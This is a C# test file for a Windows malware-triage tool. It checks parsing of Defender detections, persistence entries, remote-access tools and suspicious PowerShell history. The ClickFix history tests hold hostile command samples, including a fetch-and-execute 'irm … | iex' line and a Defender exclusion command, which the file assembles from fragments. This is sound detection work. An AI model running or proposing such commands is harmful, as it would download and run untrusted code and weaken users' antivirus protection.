using System.Collections.Generic;
using System.Linq;
using Spor.Modules;
using Xunit;

namespace Spor.Tests
{
    /// <summary>
    /// Review of 22 Spor 0.19.0 logs (2026-12-06 .. 12-13): bugs and misses found there. Command texts are built from parts: Defender
    /// quarantines files that hold a whole ClickFix line.
    /// </summary>
    public class LogReview20Tests
    {
        static readonly string Iex = "i" + "ex", Irm = "i" + "rm", Iwr = "i" + "wr";

        // ---- RemoteAccess: event paths .NET Framework refuses no longer skip the Action1 and UltraVNC checks ----

        [Theory]
        [InlineData(@"C:\Users\anna\Downloads\a.wsf->(SCRIPT0000)->[WSF]", "agent1_remote.exe", false)]
        [InlineData(@"C:\Users\anna\Downloads\a.zip|https://example.com/a.zip", "winvnc.exe", false)]
        [InlineData(@"C:\Program Files\uvnc bvba\UltraVNC\WinVNC.exe", "winvnc.exe", true)]
        [InlineData(@"C:\Windows\Action1\agent1_remote.exe", "agent1_remote.exe", true)]
        [InlineData(null, "winvnc.exe", false)]
        public void AFileNameTestThatDoesNotThrow(string path, string name, bool expected) =>
            Assert.Equal(expected, RemoteAccess.LeafIs(path, name));

        // ---- Defender: a detection only MPLog has ----

        [Fact]
        public void AnMpLogDetectionNamesItsThreatAndFile()
        {
            var d = Security.MpDetection(@"DETECTIONEVENT MPSOURCE_REALTIME Trojan:Win64/Example.BA!MTB file:C:\Users\anna\AppData\Local\Google\Update\134.0.1\chrome_app.dll;");
            Assert.NotNull(d);
            Assert.Equal("Trojan:Win64/Example.BA!MTB", d.Value.Threat);
            Assert.Equal(new[] { @"C:\Users\anna\AppData\Local\Google\Update\134.0.1\chrome_app.dll" }, d.Value.Files);
        }

        [Fact]
        public void AnMpLogDetectionWithSpacesAndAProcess()
        {
            var d = Security.MpDetection(@"DETECTIONEVENT MPSOURCE_REALTIME Behavior:Win32/Example file:C:\Users\anna\Down loads\a b.exe;process:6976;");
            Assert.Equal(new[] { @"C:\Users\anna\Down loads\a b.exe" }, d.Value.Files);
        }

        [Fact]
        public void TheAddLineRepeatsTheEventAndIsNotCounted() =>
            Assert.Null(Security.MpDetection(@"DETECTION_ADD#1 Trojan:Win32/Example!rfn file:C:\Users\anna\a.msi PropBag [length: 0, data: (null)]"));

        // ---- Jump lists: a file in a shared local folder is local ----

        [Theory]
        [InlineData(3, @"\\PC\Users", null)]                     // fixed volume and a share name: a shared local folder
        [InlineData(-1, @"\\PC\share", "on a network share")]   // only the share
        [InlineData(4, null, "on a network share")]
        [InlineData(2, null, "on a removable drive")]
        [InlineData(3, null, null)]
        public void WhereALinkPoints(int driveType, string net, string where) =>
            Assert.Equal(where, new Lnk { DriveType = driveType, Net = net }.Where);

        // ---- TypeLib: one why: line per target and reason ----

        [Fact]
        public void ManyKeysOfOneTargetAreOneReason() =>
            Assert.Equal(@"TypeLib HKU\anna\Software\Classes\TypeLib\{A}\1.0\0\win64 and 21 more: per-user entry overrides the machine one",
                Persistence.TypeLibWhy(new[] { @"HKU\anna\Software\Classes\TypeLib\{A}\1.0\0\win64" }.Concat(Enumerable.Repeat("k", 21)).ToList(),
                                       new[] { "per-user entry overrides the machine one" }));

        [Fact]
        public void OneKeyIsNamed() =>
            Assert.Equal(@"TypeLib HKLM\x: a script, not a type library", Persistence.TypeLibWhy(new[] { @"HKLM\x" }, new[] { "a script, not a type library" }));

        // ---- Services installed again and again with a new file name (CPUID SDK) ----

        [Fact]
        public void RenamedInstallsFoldIntoTheNewest()
        {
            const string Sdk = @"C:\ProgramData\CPUID Software\sdk\";
            var installs = new List<(string, string)>
            {
                ("cpuz160", Sdk + "aaaa.sys"), ("WinRing0x64", @"C:\Program Files\X\WinRing0x64.sys"), ("cpuz160", Sdk + "bbbb.sys"),
                ("cpuz160", Sdk + "cccc.sys"), ("cpuz160", Sdk + "dddd.sys"),
            };
            var f = Persistence.FoldRenamedInstalls(installs);
            Assert.Equal(new[] { false, true, false, false, true }, f.Select(x => x.Shown));
            Assert.Equal(3, f[4].Others);
            Assert.Equal(0, f[4].First);
            Assert.Equal(0, f[1].Others);
        }

        [Fact]
        public void TheSameFileInstalledAgainIsNotFoldedHere()
        {
            // identical repeats: the SUMMARY's own "+N more times" (and the aggressive whitelist) handle them
            var installs = Enumerable.Repeat(("vgk", @"C:\Program Files\Riot Vanguard\vgk.sys"), 5).ToList();
            Assert.All(Persistence.FoldRenamedInstalls(installs), x => Assert.True(x.Shown));
        }

        [Fact]
        public void TwoNamesAreNotYetAFold()
        {
            var installs = new List<(string, string)> { ("x", @"C:\ProgramData\V\a.sys"), ("x", @"C:\ProgramData\V\b.sys") };
            Assert.All(Persistence.FoldRenamedInstalls(installs), x => Assert.True(x.Shown));
        }

        // ---- Native messaging: Chrome writes the host with forward slashes ----

        [Fact]
        public void AHostWithForwardSlashes()
        {
            const string Cmd = @"C:\WINDOWS\system32\cmd.exe";
            const string Pipes = @" < \\.\pipe\chrome.nativeMessaging.in.5cdc283270e2bf80 > \\.\pipe\chrome.nativeMessaging.out.5cdc283270e2bf80";
            Assert.Equal(@"C:\Users\anna\AppData\Local\Programs\Softdeluxe\Free Download Manager\wenativehost.exe", Processes.NativeMessagingHost(Cmd,
                Cmd + @" /d /s /c """"C:/Users/anna/AppData/Local/Programs/Softdeluxe/Free Download Manager/wenativehost.exe"" chrome-extension://ahmpjcflkgiildlgicmcieglgoilbfdp/ --parent-window=0""" + Pipes));
        }

        // ---- A locked program in a drop location ----

        [Theory]
        [InlineData(@"C:\ProgramData\acle\acle.exe", "> 500 MB, not hashed, no access", true)]
        [InlineData(@"C:\ProgramData\gloclastash\gloclastash.exe", "no access", true)]
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\x.exe", "no access", true)]
        [InlineData(@"C:\Program Files\Vendor\svc.exe", "no access", false)]                 // trusted location: an AV's protected file
        [InlineData(@"C:\Users\anna\AppData\Local\Programs\App\app.exe", "no access", false)]   // an installed per-user app
        [InlineData(@"C:\ProgramData\acle\acle.exe", "> 500 MB, not hashed", false)]           // readable: its signature was checked
        public void LockedInADropLocation(string prog, string status, bool locked)
        {
            Assert.Equal(locked, Ctx.LockedDrop(prog, status));
            Assert.Equal(locked, Ctx.Unverified(prog, status));
        }

        [Fact]
        public void TheReasonSaysWhenItIsTooBigToo()
        {
            Assert.Contains("too big to hash", Ctx.LockedReason("> 500 MB, not hashed, no access"));
            Assert.DoesNotContain("too big", Ctx.LockedReason("no access"));
        }

        // ---- PowerShell history: help and pictures are no finding; the worst lines first ----

        [Theory]
        [InlineData("iwr")]
        [InlineData("iwr help")]
        [InlineData("iwr -?")]
        [InlineData("Get-Help Invoke-WebRequest -Full")]
        [InlineData(@"curl -L ""https://example.com/cat.jpg"" -o ""cat.jpg""")]
        public void NotSuspicious(string line) => Assert.False(ClickFix.HistorySuspicious(line), line);

        [Fact]
        public void StillSuspicious()
        {
            Assert.True(ClickFix.HistorySuspicious(Irm + " https://example.com/a | " + Iex));
            Assert.True(ClickFix.HistorySuspicious("curl -L https://example.com/a.exe -o a.exe"));
            Assert.True(ClickFix.HistorySuspicious(@"curl -L https://example.com/a.jpg -o a.jpg; start a.jpg"));   // a second command
        }

        [Fact]
        public void RunningWhatWasFetchedRanksFirst()
        {
            Assert.Equal(2, ClickFix.HistoryRank(Irm + " https://example.com/a | " + Iex));
            Assert.Equal(1, ClickFix.HistoryRank(@"Add-MpPreference -ExclusionPath C:\Users\anna"));
            Assert.Equal(0, ClickFix.HistoryRank(Iwr + " https://example.com/a -OutFile a.zip"));
        }

        // ---- Store app folders: only theirs are left out ----

        [Theory]
        [InlineData(@"C:\Users\anna\AppData\Local\Packages\Microsoft.WindowsStore_8wekyb3d8bbwe", true)]
        [InlineData(@"C:\Users\anna\AppData\Local\Packages\Extensions", false)]   // no app's: a malicious extension's folder
        [InlineData(@"C:\Users\anna\AppData\Local\Packages", false)]
        [InlineData(@"C:\Users\anna\.nuget\packages", true)]
        [InlineData(@"C:\Users\anna\AppData\Local\Vendor", false)]
        public void StoreAppFolders(string folder, bool skipped) => Assert.Equal(skipped, Util.StoreSkip(folder));

        // ---- names ----

        [Fact]
        public void TheKernelsNameIsWindowsOwn() => Assert.True(Rules.SystemNameCandidate("ntoskrnl.exe"));

        [Theory]
        [InlineData(@"C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{0A1B2C3D-0000-0000-0000-000000000000}\MpKslDrv1a2b3c4d.sys", false)]
        [InlineData(@"C:\ProgramData\Microsoft\Windows Defender\Definition Updates\{0A1B2C3D-0000-0000-0000-000000000000}\MpKsl1a2b3c4d.sys", true)]
        [InlineData(@"C:\ProgramData\Example\MpKsl1a2b3c4d.sys", false)]
        public void DefendersScanDriver(string path, bool own) => Assert.Equal(own, Rules.DefenderDriver.IsMatch(path));
    }
}
